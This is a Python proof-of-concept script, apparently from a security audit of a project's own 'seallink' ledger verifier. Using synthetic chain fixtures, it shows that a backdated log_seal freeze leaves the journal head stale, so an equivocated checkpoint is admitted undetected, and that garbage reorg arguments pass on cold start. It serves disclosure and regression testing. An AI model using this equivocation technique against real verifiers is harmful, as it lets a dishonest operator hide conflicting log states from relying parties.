#!/usr/bin/env python3
"""PoC for H-S4-13 (Class I — MEDIUM): `0x0b(log_seal)` Rollback Grace Fails to Persist Rolled-Back
Head (Enabling Undetected Equivocation at Frozen Head) + Silent Acceptance of Garbage `reorg_prev_*`.

Normative Citations & Code Locations:
  - spec/SPEC-05-contracts-and-credentials.md §4.1 item 4(c) (L110), §6 item 2 (L186, L195, L199)
  - tools/seallink_verifier.py:
      - verify_log_checkpoint (L11968-11976 & L12381-12413):
          When backdated `0x0b(role="log_seal", h_c)` triggers `allow_freeze_rollback = True`
          (rolling back from frozen `max_seq = 3` at h=749006 to valid `cp_2` at seq=2, h=749002 < h_c=749005),
          `_should_persist_lh` (L12382: `cand_b["max_seq"] > cur_ex["max_seq"]`) returns False, leaving
          `journal.log_heads[L0]` permanently stuck at frozen `max_seq = 3`!
          Consequently, equivocation detection (`L11976: p["seq"] == ex_head["max_seq"]`) NEVER fires at
          `seq = 2` -> `verify_log_checkpoint` ADMITS BOTH `cp_2` AND an equivocated `cp_2_evil` (distinct
          `checkpoint_state_id` at `seq = 2`) on the SAME `FencedJournal` with ZERO `LOG_COMPROMISED`!
      - verify_log_checkpoint (L11967-12244):
          On cold start (`ex_head is None`) and same-seq (`p["seq"] == ex_head["max_seq"]`), bogus/corrupted
          `reorg_prev_checkpoint` / `reorg_prev_consistency_proof` arguments are silently ignored (`ADMIT`)!

What this PoC proves empirically against unmodified tools/seallink_verifier.py (Draft 2020-12 ON):
  1. POSITIVE EXPLOIT #1 (`0x0b(log_seal)` Rollback Equivocation Blind Spot):
     - Verifier persists `L0` at `max_seq = 3` (h=749006).
     - Owner broadcasts backdated `0x0b(role="log_seal", h_c=749005)` at h=749007.
     - Verifier admits valid frozen head `cp_2` (`seq = 2, h = 749002 < 749005`) via rollback grace —
       `journal.log_heads[L0]["max_seq"]` remains stuck at `3`!
     - On a reorged fork (same journal!), dishonest operator presents equivocated `cp_2_evil`
       (`seq = 2, h = 749002`, DIFFERENT `checkpoint_state_id` and DIFFERENT `denials_root`!):
       `verify_log_checkpoint(cp_2_evil, ..., journal=j)` RETURNS **ADMIT** WITH ZERO `LOG_COMPROMISED`!
  2. POSITIVE EXPLOIT #2 (Silent Garbage `reorg_prev_*` Acceptance on Cold Start):
     - Cold `verify_log_checkpoint` with garbage `reorg_prev_checkpoint={"bogus": True}`,
       `reorg_prev_consistency_proof={"first": 999, "second": 1, "hashes": ["zz"]}` returns **ADMIT**!
  3. NEGATIVE CONTROL:
     - When `journal.log_heads[L0]` IS at `max_seq = 2` (normal non-rollback case), submitting the exact
       same equivocated `cp_2_evil` immediately persists durable **`LOG_COMPROMISED`** and refuses!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s4-13:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-s4-13-h:{label}".encode()).hex()


def _bh(h: int, tag: str = "a") -> str:
    return _h32(f"blk-{tag}-{h}")


def _make_chain(tag: str = "a", tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {(_bh(h, tag) if h >= 749002 else _bh(h, "base")): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund-tx")
    return {
        "network": "main", "genesis": GENESIS, "tip_height": tip_h, "tip_hash": _bh(tip_h, tag),
        "tip_header_time": now - 60, "tip_first_sight": now - 30, "now": now,
        "clock_watermark": now - 100, "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10], "best_header_height": tip_h,
        "in_ibd": False, "txindex": True, "node_reachable": True,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": _bh(tip_h, tag)}, "end": {"height": tip_h, "hash": _bh(tip_h, tag)}},
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h, tag), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h, tag), "healthy": True},
        ],
        "blocks": blks, "block_times": btimes, "names": {},
        "txs": {ftx: {"block_hash": _bh(tip_h - 2500, "base"), "block_time": btimes[str(tip_h - 2500)], "confirmed_height": tip_h - 2500, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
        "_fund_txid": ftx, "_fund_k": fk, "_tag": tag,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = ki or ch["_fund_k"]
    return make_segwit_input(ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def _add_tx(ch: dict[str, Any], txid: str, h: int, outs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None) -> None:
    bh_s = _bh(h, ch["_tag"]) if h >= 749002 else _bh(h, "base")
    ch["txs"][txid] = {
        "block_hash": bh_s, "block_time": ch["block_times"][str(h)], "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)], "outputs": copy.deepcopy(outs),
    }


def _clean_ch(ch: dict[str, Any]) -> ChainView:
    return ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)

    iss_own, iss_cred, seal_k = _kp("owner"), _kp("cred"), _kp("seal")
    iss_reg = {"txid": _h32("iss-reg"), "vout": 0}
    iss_pin = {"name": "id/uni", "owner_policy": iss_own["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [iss_cred["xonly"]]}}

    gen_tx = _h32("l0-gen")
    gen_op = {"txid": gen_tx, "vout": 0}
    l0 = sl.compute_log_id("main", GENESIS, "cred", "id/uni", iss_reg, gen_op)

    cp1 = sl.sign_envelope({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": l0, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_log_outpoint": gen_op,
        "role": "cred", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }, [iss_cred["sk"]])
    sid1 = sl.checkpoint_state_id(cp1["payload"])
    c1 = sl.ckpt_leaf(1, sid1)
    tx1 = _h32("tx1")

    # Honest cp2 at seq=2 (h=749002)
    cp2 = sl.sign_envelope({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([c1]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": l0, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": sid1,
        "prev_log_outpoint": {"txid": tx1, "vout": 1}, "role": "cred", "seq": 2, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }, [iss_cred["sk"]])
    sid2 = sl.checkpoint_state_id(cp2["payload"])
    c2 = sl.ckpt_leaf(2, sid2)
    tx2 = _h32("tx2")

    # Equivocated cp2_evil at seq=2 (h=749002 on reorg fork, DIFFERENT denials_root -> DIFFERENT checkpoint_state_id!)
    cp2_evil = sl.sign_envelope({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([c1]).hex(),
        "cumulative_entries_count": 0, "denials_root": _h32("equivocated-denials-root"), "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": l0, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": sid1,
        "prev_log_outpoint": {"txid": tx1, "vout": 1}, "role": "cred", "seq": 2, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }, [iss_cred["sk"]])
    assert sl.checkpoint_state_id(cp2_evil["payload"]) != sid2
    tx2_evil = _h32("tx2-evil")

    # cp3 at seq=3 (h=749006, later frozen by backdated 0x0b(log_seal, h_c=749005)!)
    cp3 = sl.sign_envelope({
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.rfc9162_mth([c1, c2]).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op, "issuer": iss_pin, "log_id": l0, "network": "main",
        "next_log_policy": seal_k["owner_pol"], "next_log_vout": 1, "prev_checkpoint_id": sid2,
        "prev_log_outpoint": {"txid": tx2, "vout": 1}, "role": "cred", "seq": 3, "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }, [iss_cred["sk"]])
    tx3 = _h32("tx3")

    # Phase 1: Before 0x0b freeze, verifier persists cp3 (max_seq=3, confirmed_height=749006)
    ch1 = _make_chain("a", tip_h=749006)
    rec1 = make_name_history("id/uni", iss_reg, iss_own["owner_pol"], {"link": {"cred": iss_cred["xonly"]}}, first_height=748000, update_height=748500)
    prev_u = rec1["updates"][-1]["txid"]
    for u in rec1["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"], "base")
        u["block_time"] = ch1["block_times"][str(u["confirmed_height"])]
    ch1["names"]["id/uni"] = rec1
    _add_tx(ch1, gen_tx, 749000, {"0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": tx1}})
    _add_tx(ch1, tx1, 749001, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1)).hex(), "value_sat": 0}, "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": tx2}}, inputs=[_w_in(ch1, gen_tx, 0, seal_k)])
    _add_tx(ch1, tx2, 749002, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp2)).hex(), "value_sat": 0}, "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": tx3}}, inputs=[_w_in(ch1, tx1, 1, seal_k)])
    _add_tx(ch1, tx3, 749006, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp3)).hex(), "value_sat": 0}, "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}}, inputs=[_w_in(ch1, tx2, 1, seal_k)])

    # POSITIVE EXPLOIT #2: Cold start silently accepts bogus/malformed reorg_prev_*!
    r_garbage = v.verify_log_checkpoint(
        cp3, tx3, _clean_ch(ch1),
        reorg_prev_checkpoint={"not": "a-checkpoint"},
        reorg_prev_checkpoint_txid="not-a-txid",
        reorg_prev_consistency_proof={"first": 999, "second": 1, "hashes": ["zz"]},
    )
    assert r_garbage.verdict == "ADMIT", f"Expected silent garbage reorg_prev_* ADMIT, got {r_garbage}"

    # Seed journal at max_seq=3 (h=749006)
    j = FencedJournal(_h32("j-s4-13"), chain_scope=("main", GENESIS))
    assert v.verify_log_checkpoint(cp3, tx3, _clean_ch(ch1), journal=j).verdict == "ADMIT"
    assert j.log_heads[l0]["max_seq"] == 3

    # Phase 2: Backdated 0x0b(log_seal, h_c=749005) confirms at h=749007
    op0b = sl.encode_opreturn(0x0B, sl.signing_digest({
        "genesis": GENESIS, "h_c": 749005, "issuer": {"name": "id/uni", "registration": iss_reg},
        "name_input": {"txid": prev_u, "vout": 0}, "role": "log_seal", "type": "seallink-credential-break/1",
    }).hex(), h_c=749005).hex()

    def _build_frozen_chain(tag: str, cp_at_2: dict[str, Any], tid_at_2: str, *, include_tx3: bool) -> ChainView:
        ch_f = _make_chain(tag, tip_h=749008)
        rec_f = make_name_history(
            "id/uni", iss_reg, iss_own["owner_pol"], {"link": {"cred": iss_cred["xonly"]}},
            first_height=748000, update_height=748500,
            extra_updates=[{"txid": _h32(f"freeze-{tag}"), "confirmed_height": 749007, "value": {"link": {"cred": iss_cred["xonly"]}}, "opreturn_hex": op0b}],
        )
        for u in rec_f["updates"]:
            uh = u["confirmed_height"]
            u["block_hash"] = _bh(uh, tag) if uh >= 749002 else _bh(uh, "base")
            u["block_time"] = ch_f["block_times"][str(uh)]
        ch_f["names"]["id/uni"] = rec_f
        _add_tx(ch_f, gen_tx, 749000, {"0": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": tx1}})
        _add_tx(ch_f, tx1, 749001, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1)).hex(), "value_sat": 0}, "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000, "spent_by_txid": tid_at_2}}, inputs=[_w_in(ch_f, gen_tx, 0, seal_k)])
        v1_2: dict[str, Any] = {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}
        if include_tx3:
            v1_2["spent_by_txid"] = tx3
        _add_tx(ch_f, tid_at_2, 749002, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp_at_2)).hex(), "value_sat": 0}, "1": v1_2}, inputs=[_w_in(ch_f, tx1, 1, seal_k)])
        if include_tx3:
            _add_tx(ch_f, tx3, 749006, {"0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp3)).hex(), "value_sat": 0}, "1": {"script_pubkey_hex": seal_k["p2wpkh_spk"], "value_sat": 1000}}, inputs=[_w_in(ch_f, tid_at_2, 1, seal_k)])
        return _clean_ch(ch_f)

    # Rollback grace ADMITS cp2 (seq=2 < h_c=749005), yet leaves journal.log_heads[L0] stuck at max_seq=3!
    cv_2_honest = _build_frozen_chain("a", cp2, tx2, include_tx3=True)
    r_rb1 = v.verify_log_checkpoint(cp2, tx2, cv_2_honest, journal=j)
    assert r_rb1.verdict == "ADMIT" and j.log_heads[l0]["max_seq"] == 3

    # POSITIVE EXPLOIT #1: On reorged fork with equivocated cp2_evil (distinct checkpoint_state_id at seq=2!),
    # the SAME journal ADMITS cp2_evil with ZERO LOG_COMPROMISED detection!
    cv_2_evil = _build_frozen_chain("b", cp2_evil, tx2_evil, include_tx3=False)
    r_rb_evil = v.verify_log_checkpoint(cp2_evil, tx2_evil, cv_2_evil, journal=j)
    assert r_rb_evil.verdict == "ADMIT", f"Expected undetected rollback equivocation ADMIT, got {r_rb_evil}"
    assert j.lookup_closure({"log_id": l0, "role": "cred", "subject_kind": "log"}) is None

    # NEGATIVE CONTROL: When journal.log_heads[L0] actually persisted cp2 at max_seq=2 (no rollback stuck at 3),
    # submitting the exact same cp2_evil immediately detects equivocation and persists LOG_COMPROMISED!
    j_ctrl = FencedJournal(_h32("j-s4-13-ctrl"), chain_scope=("main", GENESIS))
    assert v.verify_log_checkpoint(cp2, tx2, cv_2_honest, journal=j_ctrl).verdict == "ADMIT"
    assert j_ctrl.log_heads[l0]["max_seq"] == 2
    r_ctrl_evil = v.verify_log_checkpoint(cp2_evil, tx2_evil, cv_2_evil, journal=j_ctrl)
    assert r_ctrl_evil.verdict == "REFUSE" and r_ctrl_evil.refusal_code == "LOG_COMPROMISED", r_ctrl_evil
    assert j_ctrl.lookup_closure({"log_id": l0, "role": "cred", "subject_kind": "log"}) is not None

    print("PASS H-S4-13 (Class I MEDIUM): 0x0b(log_seal) rollback left journal.log_heads[L0] stuck at max_seq=3, "
          "allowing BOTH cp_2 and equivocated cp_2_evil to ADMIT on the same journal without LOG_COMPROMISED "
          "(control persisted max_seq=2 and closed LOG_COMPROMISED); cold start also silently accepted garbage reorg_prev_*.")


if __name__ == "__main__":
    main()
